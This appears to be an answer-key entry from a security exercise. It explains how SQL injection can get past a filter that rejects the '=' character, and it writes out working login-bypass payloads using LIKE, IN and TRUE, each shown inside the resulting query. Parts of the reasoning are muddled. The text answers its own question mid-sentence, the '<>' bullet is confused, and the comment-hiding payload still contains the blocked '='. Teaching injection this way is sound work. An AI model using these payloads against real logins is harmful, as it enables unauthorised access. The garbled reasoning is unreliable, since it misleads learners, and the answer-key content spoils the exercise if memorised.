# Answer B.4: Defeating an "equals sign" filter (1 point)

**Even if the server rejects any input that contains the literal character `=` (e.g., `' OR '1' = '1` or `' OR 'a' = 'a`), an attacker can still construct a payload that yields a true predicate without using the `=` operator.**

### Reasoning
1. **What the filter blocks**
   - The filter scans the raw request for the character `=` and rejects the request if it appears anywhere in the user‑supplied string.
   - This is a *character‑based* blacklist; it does not understand the semantics of the SQL expression.

2. **Logical equivalence without `=`**
   - In SQL there are many ways to produce a condition that is always true **without** using the equality operator:
     * **`LIKE` with a wildcard that matches any string**:
       ```
       ' OR '1' LIKE '1' --
       ```
       The pattern `'1' LIKE '1'` is true, but it still contains `=`? No, `LIKE` does not use `=`.
     * **`IN` with a single element**:
       ```
       ' OR '1' IN ('1') --
       ```
       The `IN` predicate evaluates to true and contains no `=`.
     * **`<>` (not equal) with a tautology** – unfortunately uses `<>`, not `=`; still acceptable because `=` is not present.
     * **`IS NULL OR IS NOT NULL` trick** – can use a column that is known to be NOT NULL, e.g. `username IS NOT NULL`, which is always true for rows where the column is defined.
     * **`TRUE` literal** (supported by many DBMSs):
       ```
       ' OR TRUE --
       ```
       Directly inject the Boolean constant `TRUE`.
     * **`1=1` can be expressed as `1`** in contexts where the DB treats a non‑zero numeric literal as true, e.g. `WHERE 1`. By breaking out of the quoted string and then adding `--` to comment out the rest, the injected part can be simply `1`.

3. **Concrete bypass payloads**
   - **Using `LIKE`**:
     ```
     ' OR '1' LIKE '1' --
     ```
     After concatenation:
     ```sql
     SELECT * FROM users WHERE username='' OR '1' LIKE '1' --'
     ```
     The `LIKE` predicate is true, and no `=` character occurs.
   - **Using `IN`**:
     ```
     ' OR 'a' IN ('a') --
     ```
     Results in:
     ```sql
     SELECT * FROM users WHERE username='' OR 'a' IN ('a') --'
     ```
   - **Using the Boolean literal `TRUE`** (MySQL, PostgreSQL, SQLite support it):
     ```
     ' OR TRUE --
     ```
     Becomes:
     ```sql
     SELECT * FROM users WHERE username='' OR TRUE --'
     ```
   - **Using a comment to hide the `=`** (if the filter only looks for the character before comment removal):
     ```
     ' OR '1' /*=*/ '1' --
     ```
     The `=` is inside a comment block, so the raw input does not contain the literal `=` outside comments. After the DB parses, the comment is ignored and the expression reduces to `'1' '1'` which may be interpreted as a string literal concatenation; however, many DBMSs allow `/*=*/` to be ignored, leaving the condition `'1' '1'` which is a syntax error, so better to use the previous approaches.

4. **Why the bypass works**
   - The filter is *syntactic* and only looks for a single character. By using alternative SQL operators (`LIKE`, `IN`, `TRUE`) that achieve the same logical effect (a condition that evaluates to true for every row), the attacker sidesteps the blacklist.
   - The injected payload still closes the original string literal (the leading `'`) and injects a new logical clause; the rest of the original query is commented out with `--` to avoid syntax problems.

### Summary
Even when an application rejects any input containing `=`, an attacker can defeat the defence by:
* substituting `=`‑based predicates with equivalents such as `LIKE '...'`, `IN ('...')`, or the boolean constant `TRUE`,
* or by using any expression that is always true and does not involve the `=` character.
A robust defence therefore must employ proper parameterisation or escaping rather than simple character blacklists.
